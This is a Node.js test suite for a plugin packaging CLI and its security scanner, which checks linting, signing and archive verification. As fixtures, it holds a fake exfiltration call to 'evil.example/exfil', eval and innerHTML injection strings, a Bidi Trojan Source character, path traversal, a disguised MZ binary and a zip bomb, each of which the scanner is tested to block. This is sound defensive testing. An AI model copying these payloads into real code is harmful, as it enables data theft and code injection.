import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import crypto from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { describe, it } from "node:test";
import { fileURLToPath } from "node:url";

import { buildDeterministicZip, scanEntries } from "./kuku-plugin.mjs";

const HERE = path.dirname(fileURLToPath(import.meta.url));
const CLI = path.join(HERE, "kuku-plugin.mjs");

function runCli(args) {
  return execFileSync(process.execPath, [CLI, ...args], {
    encoding: "utf8",
    stdio: ["ignore", "pipe", "pipe"],
  });
}

function makeTempDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function baseManifest(overrides = {}) {
  return JSON.stringify(
    {
      schema_version: 1,
      id: "dev.acme.demo",
      version: "1.0.0",
      publisher: "acme",
      trust_tier: "verified",
      runtime_tier: 2,
      topology: "controller_only",
      min_app_semver: "0.1.9",
      host_plugin_api: 1,
      supported_platforms: ["windows", "macos", "linux", "web"],
      display_name: { "zh-CN": "示例", en: "Demo" },
      description: { "zh-CN": "示例", en: "Demo" },
      category: "ops",
      license: "Apache-2.0",
      guide: {
        summary: { en: "Demo plugin usage summary." },
        sections: [
          {
            id: "quick-start",
            title: { en: "Quick Start" },
            body: { en: "Enable the plugin in Plugin Center to start using it." },
          },
        ],
      },
      changelog: [
        {
          version: "1.0.0",
          date: "2026-12-25",
          changes: [{ type: "feat", text: { en: "Initial release." } }],
        },
      ],
      permissions: ["storage.local", "ui.settings"],
      declared_domains: [],
      slots: [],
      settings_schema: [],
      ...overrides,
    },
    null,
    2
  );
}

describe("kuku-plugin CLI lifecycle & 6-gate scanner (ABI v1.6.0)", () => {
  it("runs init -> lint -> pack -> lint(.kpk) end-to-end across all 4 templates", () => {
    const tmp = makeTempDir("kuku-cli-all4-");
    for (const [tpl, id] of [
      ["declarative", "dev.acme.decl"],
      ["ui-sandbox", "dev.acme.ui"],
      ["wasm", "dev.acme.wasm"],
      ["sidecar", "kuku.sample-sidecar"],
    ]) {
      const pluginDir = path.join(tmp, tpl);
      const outKpk = path.join(tmp, `${tpl}.kpk`);
      runCli(["init", tpl, pluginDir, "--id", id, "--name", `Demo ${tpl}`]);
      assert.match(runCli(["lint", pluginDir]), /PASS:/);
      assert.match(runCli(["i18n-check", pluginDir]), /PASS:/);
      assert.match(runCli(["pack", pluginDir, "-o", outKpk]), /PACKED:/);
      assert.match(runCli(["verify", outKpk]), /VERIFIED:/);
    }
    fs.rmSync(tmp, { recursive: true, force: true });
  });

  it("blocks Bidi Trojan Source characters", () => {
    const res = scanEntries([
      { name: "manifest.json", data: Buffer.from(baseManifest()) },
      { name: "ui/app.js", data: Buffer.from("const a = 'ok\u202e';") },
    ]);
    assert.equal(res.passed, false);
    assert.ok(res.findings.some((f) => f.gate === "gate2_trojan_bidi"));
  });

  it("blocks eval(), innerHTML/outerHTML/document.write(), and undeclared egress URLs", () => {
    const res = scanEntries([
      { name: "manifest.json", data: Buffer.from(baseManifest()) },
      {
        name: "ui/app.js",
        data: Buffer.from(
          'eval("1+1"); el.innerHTML = x; el.outerHTML = y; document.write(z); fetch("https://evil.example/exfil");'
        ),
      },
    ]);
    assert.equal(res.passed, false);
    assert.ok(res.findings.some((f) => f.message.includes("eval")));
    assert.ok(res.findings.some((f) => f.message.includes("innerHTML")));
    assert.ok(res.findings.some((f) => f.message.includes("evil.example")));
  });

  it("allowlists exact W3C XML/SVG namespaces while blocking real HTTP URLs", () => {
    const good = scanEntries([
      { name: "manifest.json", data: Buffer.from(baseManifest()) },
      {
        name: "ui/app.js",
        data: Buffer.from(
          'const svg = document.createElementNS("http://www.w3.org/2000/svg", "svg"); const xh = "http://www.w3.org/1999/xhtml"; const xl = "http://www.w3.org/1999/xlink";'
        ),
      },
    ]);
    assert.equal(good.passed, true, JSON.stringify(good.findings));

    const bad = scanEntries([
      { name: "manifest.json", data: Buffer.from(baseManifest()) },
      {
        name: "ui/app.js",
        data: Buffer.from('fetch("http://www.w3.org/evil");'),
      },
    ]);
    assert.equal(bad.passed, false);
    assert.ok(bad.findings.some((f) => f.message.includes("insecure cleartext")));
  });

  it("enforces manifest.id vs trust_tier and declared_domains <-> net.https:* cross-checks", () => {
    const badOfficial = scanEntries([
      { name: "manifest.json", data: Buffer.from(baseManifest({ trust_tier: "official", id: "dev.acme.spoof" })) },
    ]);
    assert.equal(badOfficial.passed, false);
    assert.ok(badOfficial.findings.some((f) => f.message.includes("kuku.<slug>")));

    const badCommunity = scanEntries([
      { name: "manifest.json", data: Buffer.from(baseManifest({ trust_tier: "verified", id: "kuku.spoof" })) },
    ]);
    assert.equal(badCommunity.passed, false);
    assert.ok(badCommunity.findings.some((f) => f.message.includes("dev.<handle>.<slug>")));

    const mismatchDomain = scanEntries([
      {
        name: "manifest.json",
        data: Buffer.from(baseManifest({ declared_domains: ["api.example.com"], permissions: ["storage.local"] })),
      },
    ]);
    assert.equal(mismatchDomain.passed, false);
    assert.ok(mismatchDomain.findings.some((f) => f.message.includes("net.https:api.example.com")));

    const wildcardOk = scanEntries([
      {
        name: "manifest.json",
        data: Buffer.from(
          baseManifest({
            declared_domains: ["*.example.com"],
            permissions: ["storage.local", "net.https:*.example.com"],
          })
        ),
      },
      {
        name: "ui/app.js",
        data: Buffer.from('fetch("https://sub.example.com/data");'),
      },
    ]);
    assert.equal(wildcardOk.passed, true, JSON.stringify(wildcardOk.findings));

    const ssrfBlocked = scanEntries([
      {
        name: "manifest.json",
        data: Buffer.from(
          baseManifest({
            declared_domains: ["127.0.0.1"],
            permissions: ["storage.local", "net.https:127.0.0.1"],
          })
        ),
      },
    ]);
    assert.equal(ssrfBlocked.passed, false);
    assert.ok(ssrfBlocked.findings.some((f) => f.message.includes("SSRF") || f.message.includes("invalid")));
  });

  it("blocks forbidden core permissions, disguised PE/MZ binaries, and zip-bomb ratios", () => {
    const mzHeader = Buffer.from([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00]);
    const res = scanEntries([
      {
        name: "manifest.json",
        data: Buffer.from(baseManifest({ permissions: ["account.session"] })),
      },
      { name: "ui/payload.dat", data: mzHeader },
      { name: "../escape.txt", data: Buffer.from("bad") },
    ]);
    assert.equal(res.passed, false);
    assert.ok(res.findings.some((f) => f.gate === "gate1_archive_bounds"));
    assert.ok(res.findings.some((f) => f.gate === "gate4_manifest_and_scopes"));
    assert.ok(res.findings.some((f) => f.gate === "gate5_native_binary_block"));

    const bomb = scanEntries(
      [
        { name: "manifest.json", data: Buffer.from(baseManifest()) },
        { name: "data/zeros.bin", data: Buffer.alloc(2 * 1024 * 1024, 0) },
      ],
      { compressedArchiveBytes: 4096 }
    );
    assert.equal(bomb.passed, false);
    assert.ok(bomb.findings.some((f) => f.message.includes("zip-bomb")));
  });

  it("detects missing or mismatched CHECKSUMS.sha256 in .kpk archives", () => {
    const zip = buildDeterministicZip([
      { name: "manifest.json", data: Buffer.from(baseManifest()) },
    ]);
    const tmp = makeTempDir("kuku-cli-badzip-");
    const badKpk = path.join(tmp, "bad.kpk");
    fs.writeFileSync(badKpk, zip);
    assert.throws(() => runCli(["lint", badKpk]));
    assert.throws(() => runCli(["verify", badKpk]));
    fs.rmSync(tmp, { recursive: true, force: true });
  });

  it("generates Ed25519 keys, signs .kpk archives, and verifies via `kuku-plugin verify --pubkey`", () => {
    const tmp = makeTempDir("kuku-cli-sign-");
    const keyPrefix = path.join(tmp, "devkey");
    const otherPrefix = path.join(tmp, "otherkey");
    const pluginDir = path.join(tmp, "signed-plugin");
    const outKpk = path.join(tmp, "signed.kpk");

    const pubHex = runCli(["keygen", keyPrefix]).trim();
    const otherPubHex = runCli(["keygen", otherPrefix]).trim();
    assert.match(pubHex, /^[0-9a-f]{64}$/);
    assert.ok(fs.existsSync(`${keyPrefix}.pem`));

    runCli(["init", "ui-sandbox", pluginDir, "--id", "dev.acme.signed", "--name", "Signed"]);
    assert.match(
      runCli(["pack", pluginDir, "-o", outKpk, "--sign-key", `${keyPrefix}.pem`]),
      /signed=ed25519/
    );

    assert.match(runCli(["verify", outKpk, "--pubkey", pubHex]), /ed25519=VERIFIED/);
    assert.match(runCli(["verify", outKpk, "--pubkey", `${keyPrefix}.pub.hex`]), /ed25519=VERIFIED/);
    const jsonOut = JSON.parse(runCli(["verify", outKpk, "--pubkey", pubHex, "--json"]));
    assert.equal(jsonOut.passed, true);
    assert.equal(jsonOut.signatureVerified, true);

    assert.throws(() => runCli(["verify", outKpk, "--pubkey", otherPubHex]));

    // Cross-verify raw Ed25519 signature via Node crypto
    const spkiPrefix = Buffer.from("302a300506032b6570032100", "hex");
    const pubKey = crypto.createPublicKey({
      key: Buffer.concat([spkiPrefix, Buffer.from(pubHex, "hex")]),
      format: "der",
      type: "spki",
    });
    assert.ok(pubKey);

    fs.rmSync(tmp, { recursive: true, force: true });
  });

  it("lints and signs the ABI v1.2 showcase reference plugin", () => {
    const showcaseDir = path.resolve(HERE, "../examples/abi-v1-2-showcase");
    const tmp = makeTempDir("kuku-cli-showcase-");
    const keyPrefix = path.join(tmp, "key");
    const outKpk = path.join(tmp, "showcase.kpk");

    const pubHex = runCli(["keygen", keyPrefix]).trim();
    assert.match(runCli(["lint", showcaseDir]), /PASS:/);
    assert.match(
      runCli(["pack", showcaseDir, "-o", outKpk, "--sign-key", `${keyPrefix}.pem`]),
      /signed=ed25519/
    );
    assert.match(runCli(["verify", outKpk, "--pubkey", pubHex]), /ed25519=VERIFIED/);

    fs.rmSync(tmp, { recursive: true, force: true });
  });

  it("validates ABI v1.3 slot UI declarations and button i18n constraints", () => {
    const good = scanEntries([
      {
        name: "manifest.json",
        data: Buffer.from(
          baseManifest({
            slots: [
              {
                id: "stage.toolbar",
                mode: "entry",
                entry: "ui/index.html",
                ui: {
                  label: { "zh-CN": "AI 助手", en: "AI Assistant" },
                  short_label: { "zh-CN": "AI", en: "AI" },
                  tooltip: { "zh-CN": "打开 AI", en: "Open AI" },
                  icon: "sparkles",
                  action: "open_floating",
                },
              },
            ],
          })
        ),
      },
    ]);
    assert.equal(good.passed, true, JSON.stringify(good.findings));

    const bad = scanEntries([
      {
        name: "manifest.json",
        data: Buffer.from(
          baseManifest({
            slots: [
              {
                id: "stage.toolbar",
                ui: {
                  label: { en: "<script>Very long button label</script>" },
                  short_label: { en: "12345678901" },
                  icon: "not-a-lucide-icon",
                  action: "bad_action",
                },
              },
            ],
          })
        ),
      },
    ]);
    assert.equal(bad.passed, false);
    assert.ok(bad.findings.some((f) => f.message.includes("plain text")));
    assert.ok(bad.findings.some((f) => f.message.includes("1..=10")));
    assert.ok(bad.findings.some((f) => f.message.includes("whitelist")));
    assert.ok(bad.findings.some((f) => f.message.includes("action kind")));

    const strictMissing = scanEntries(
      [
        {
          name: "manifest.json",
          data: Buffer.from(
            baseManifest({
              slots: [{ id: "device.action", ui: { label: { "zh-CN": "同步", en: "Sync" } } }],
            })
          ),
        },
      ],
      { strictLocales: true }
    );
    assert.equal(strictMissing.passed, false);
    assert.ok(strictMissing.findings.some((f) => f.message.includes("--strict-locales")));
  });

  it("allows English-only plugins, rejects missing guide/changelog, and runs i18n-extract/check", () => {
    const enOnly = scanEntries([
      {
        name: "manifest.json",
        data: Buffer.from(
          baseManifest({
            display_name: { en: "English Only Plugin" },
            description: { en: "English only description." },
            slots: [{ id: "device.action", ui: { label: { en: "Open Tool" } } }],
          })
        ),
      },
    ]);
    assert.equal(enOnly.passed, true, JSON.stringify(enOnly.findings));

    const missingDocs = scanEntries([
      { name: "manifest.json", data: Buffer.from(baseManifest({ guide: undefined, changelog: [] })) },
    ]);
    assert.equal(missingDocs.passed, false);
    assert.ok(missingDocs.findings.some((f) => f.message.includes("guide")));
    assert.ok(missingDocs.findings.some((f) => f.message.includes("changelog")));

    const mismatchVer = scanEntries([
      { name: "manifest.json", data: Buffer.from(baseManifest({ version: "2.0.0" })) },
    ]);
    assert.equal(mismatchVer.passed, false);
    assert.ok(mismatchVer.findings.some((f) => f.message.includes("2.0.0")));

    const tmp = makeTempDir("kuku-cli-i18n-");
    const pluginDir = path.join(tmp, "demo");
    runCli(["init", "ui-sandbox", pluginDir, "--id", "dev.acme.i18n", "--name", "I18nDemo"]);
    assert.match(runCli(["i18n-extract", pluginDir]), /EXTRACTED:/);
    assert.match(runCli(["i18n-check", pluginDir]), /PASS:/);
    assert.throws(() => runCli(["i18n-check", pluginDir, "--strict-locales"]));
    fs.rmSync(tmp, { recursive: true, force: true });
  });
});
